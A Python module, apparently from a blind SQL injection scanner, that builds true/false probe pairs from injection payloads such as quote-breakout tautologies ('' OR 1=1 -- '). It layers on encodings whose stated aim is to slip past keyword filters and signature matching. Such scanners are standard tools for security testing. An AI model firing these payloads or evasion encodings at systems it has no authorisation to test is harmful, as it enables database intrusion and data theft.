"""Probe generation: boolean SQL templates crossed with encoding variants.

Every probe is emitted as a true/false pair: the same predicate with a tautology and with a
contradiction. A timing difference between the pair, or a structural difference between the
two responses, is what the engine reports.
"""

from __future__ import annotations

import hashlib
import re
from collections.abc import Iterable, Mapping, Sequence
from dataclasses import dataclass
from urllib.parse import quote

from oracle.errors import InvalidRequest, PlanError

ENCODINGS: tuple[str, ...] = (
    "raw",
    "url",
    "double_url",
    "comment_space",
    "case_upper",
    "case_alt",
)

MAX_PAYLOAD_LENGTH = 400
MAX_PLAN_SIZE = 256


@dataclass(frozen=True)
class Template:
    """One SQL boolean predicate pair."""

    name: str
    description: str
    true_payload: str
    false_payload: str

    def to_dict(self) -> dict[str, str]:
        return {
            "name": self.name,
            "description": self.description,
            "true_payload": self.true_payload,
            "false_payload": self.false_payload,
        }


DEFAULT_TEMPLATES: dict[str, Template] = {
    "or_true": Template(
        name="or_true",
        description="Quote breakout followed by an always-true disjunction.",
        true_payload="' OR 1=1 -- ",
        false_payload="' OR 1=2 -- ",
    ),
    "and_true": Template(
        name="and_true",
        description="Quote breakout followed by a tautological conjunction.",
        true_payload="' AND 1=1 -- ",
        false_payload="' AND 1=2 -- ",
    ),
    "string_tautology": Template(
        name="string_tautology",
        description="Quoted string comparison instead of numeric literals.",
        true_payload="' AND 'a'='a' -- ",
        false_payload="' AND 'a'='b' -- ",
    ),
    "nested_predicate": Template(
        name="nested_predicate",
        description="Parenthesised predicate to defeat naive keyword filters.",
        true_payload="' AND (1=1) AND 2>1 -- ",
        false_payload="' AND (1=1) AND 2<1 -- ",
    ),
    "boundary_compare": Template(
        name="boundary_compare",
        description="Greater-or-equal boundary that only differs by one operator.",
        true_payload="' AND 9>=9 -- ",
        false_payload="' AND 9<9 -- ",
    ),
}

DEFAULT_ENCODINGS: tuple[str, ...] = ("raw",)


def _validate_payload_text(payload: str, *, index: int | None = None) -> str:
    if not isinstance(payload, str):
        raise InvalidRequest("payloads must be strings", details={"index": index})
    if not payload.strip():
        raise InvalidRequest("payload must not be empty", details={"index": index})
    if len(payload) > MAX_PAYLOAD_LENGTH:
        raise InvalidRequest(
            f"payload must be at most {MAX_PAYLOAD_LENGTH} characters",
            details={"index": index, "length": len(payload)},
        )
    if "\x00" in payload or "\n" in payload or "\r" in payload:
        raise InvalidRequest(
            "payload must not contain control characters",
            details={"index": index},
        )
    return payload


def encode_payload(payload: str, encoding: str) -> str:
    """Apply one of the supported transport encodings to a payload."""
    if encoding not in ENCODINGS:
        raise PlanError(
            f"unknown encoding {encoding!r}",
            details={"valid": list(ENCODINGS)},
        )
    if encoding == "raw":
        return payload
    if encoding == "url":
        return quote(payload, safe="")
    if encoding == "double_url":
        return quote(quote(payload, safe=""), safe="")
    if encoding == "comment_space":
        return re.sub(r"\s+", "/**/", payload)
    if encoding == "case_upper":
        return payload.upper()
    return "".join(
        char.upper() if index % 2 else char.lower() for index, char in enumerate(payload)
    )


@dataclass(frozen=True)
class Probe:
    """A single payload to send at the target."""

    probe_id: str
    template: str
    encoding: str
    truth: bool
    payload: str
    description: str = ""

    def to_dict(self) -> dict[str, object]:
        return {
            "probe_id": self.probe_id,
            "template": self.template,
            "encoding": self.encoding,
            "truth": self.truth,
            "payload": self.payload,
            "description": self.description,
        }


def make_probe(
    *,
    template: str,
    encoding: str,
    truth: bool,
    payload: str,
    description: str = "",
) -> Probe:
    digest = hashlib.sha256(
        f"{template}|{encoding}|{truth}|{payload}".encode()
    ).hexdigest()[:12]
    label = "true" if truth else "false"
    return Probe(
        probe_id=f"{template}-{encoding}-{label}-{digest}",
        template=template,
        encoding=encoding,
        truth=truth,
        payload=payload,
        description=description,
    )


@dataclass(frozen=True)
class ProbePlan:
    """An ordered, reproducible set of probes."""

    probes: tuple[Probe, ...]
    templates: tuple[str, ...]
    encodings: tuple[str, ...]

    def __len__(self) -> int:
        return len(self.probes)

    def __iter__(self) -> Iterable[Probe]:
        return iter(self.probes)

    def fingerprint(self) -> str:
        """Stable digest of the ordered probe identifiers."""
        joined = "\n".join(probe.probe_id for probe in self.probes)
        return hashlib.sha256(joined.encode()).hexdigest()

    def pairs(self) -> tuple[tuple[Probe, Probe], ...]:
        """Return (true, false) pairs in plan order."""
        grouped: dict[str, dict[bool, Probe]] = {}
        order: list[str] = []
        for probe in self.probes:
            key = f"{probe.template}:{probe.encoding}"
            if key not in grouped:
                grouped[key] = {}
                order.append(key)
            grouped[key][probe.truth] = probe
        pairs: list[tuple[Probe, Probe]] = []
        for key in order:
            bucket = grouped[key]
            if True in bucket and False in bucket:
                pairs.append((bucket[True], bucket[False]))
        return tuple(pairs)

    def to_dict(self) -> dict[str, object]:
        return {
            "fingerprint": self.fingerprint(),
            "templates": list(self.templates),
            "encodings": list(self.encodings),
            "probes": [probe.to_dict() for probe in self.probes],
        }


def _resolve_templates(templates: Sequence[str] | None) -> tuple[str, ...]:
    if templates is None or len(templates) == 0:
        return tuple(DEFAULT_TEMPLATES)
    chosen: list[str] = []
    for name in templates:
        if name not in DEFAULT_TEMPLATES:
            raise PlanError(
                f"unknown template {name!r}",
                details={"valid": list(DEFAULT_TEMPLATES)},
            )
        if name not in chosen:
            chosen.append(name)
    return tuple(chosen)


def _resolve_encodings(encodings: Sequence[str] | None) -> tuple[str, ...]:
    if encodings is None or len(encodings) == 0:
        return DEFAULT_ENCODINGS
    chosen: list[str] = []
    for name in encodings:
        if name not in ENCODINGS:
            raise PlanError(f"unknown encoding {name!r}", details={"valid": list(ENCODINGS)})
        if name not in chosen:
            chosen.append(name)
    return tuple(chosen)


def build_plan(
    *,
    templates: Sequence[str] | None = None,
    encodings: Sequence[str] | None = None,
    max_probes: int | None = None,
) -> ProbePlan:
    """Build a probe plan that always contains complete true/false pairs."""
    template_names = _resolve_templates(templates)
    encoding_names = _resolve_encodings(encodings)
    probes: list[Probe] = []
    for template_name in template_names:
        template = DEFAULT_TEMPLATES[template_name]
        for encoding_name in encoding_names:
            for truth, payload in (
                (True, template.true_payload),
                (False, template.false_payload),
            ):
                probes.append(
                    make_probe(
                        template=template.name,
                        encoding=encoding_name,
                        truth=truth,
                        payload=encode_payload(payload, encoding_name),
                        description=template.description,
                    )
                )
    if max_probes is not None:
        if max_probes < 2:
            raise PlanError("max_probes must be at least 2 to keep a true/false pair")
        if max_probes > MAX_PLAN_SIZE:
            raise PlanError(f"max_probes must be at most {MAX_PLAN_SIZE}")
        probes = probes[: (max_probes // 2) * 2]
    if not probes:
        raise PlanError("the scan plan is empty")
    return ProbePlan(
        probes=tuple(probes),
        templates=template_names,
        encodings=encoding_names,
    )


def plan_from_payloads(
    payloads: Sequence[str],
    *,
    template: str = "custom",
    encoding: str = "raw",
) -> ProbePlan:
    """Wrap caller supplied payloads into a plan, preserving their order."""
    if encoding not in ENCODINGS:
        raise PlanError(f"unknown encoding {encoding!r}", details={"valid": list(ENCODINGS)})
    if not payloads:
        raise InvalidRequest("payloads must contain at least one entry")
    if len(payloads) > MAX_PLAN_SIZE:
        raise InvalidRequest(f"payloads must contain at most {MAX_PLAN_SIZE} entries")
    probes = tuple(
        make_probe(
            template=template,
            encoding=encoding,
            truth=True,
            payload=_validate_payload_text(payload, index=index),
            description="caller supplied payload",
        )
        for index, payload in enumerate(payloads)
    )
    return ProbePlan(probes=probes, templates=(template,), encodings=(encoding,))


def template_catalogue() -> list[dict[str, str]]:
    """Every built-in template, for the console and the CLI."""
    return [template.to_dict() for template in DEFAULT_TEMPLATES.values()]


def encoding_catalogue() -> list[dict[str, str]]:
    """Every supported encoding with a one line explanation."""
    explanations: Mapping[str, str] = {
        "raw": "Payload is sent exactly as written.",
        "url": "Percent encoded once, useful when the target forwards the raw query.",
        "double_url": "Percent encoded twice for targets that decode a proxy layer first.",
        "comment_space": "Whitespace replaced with inline SQL comments.",
        "case_upper": "Keywords upper cased to bypass a case sensitive keyword filter.",
        "case_alt": "Alternating letter case to defeat a naive signature match.",
    }
    return [{"name": name, "description": explanations[name]} for name in ENCODINGS]
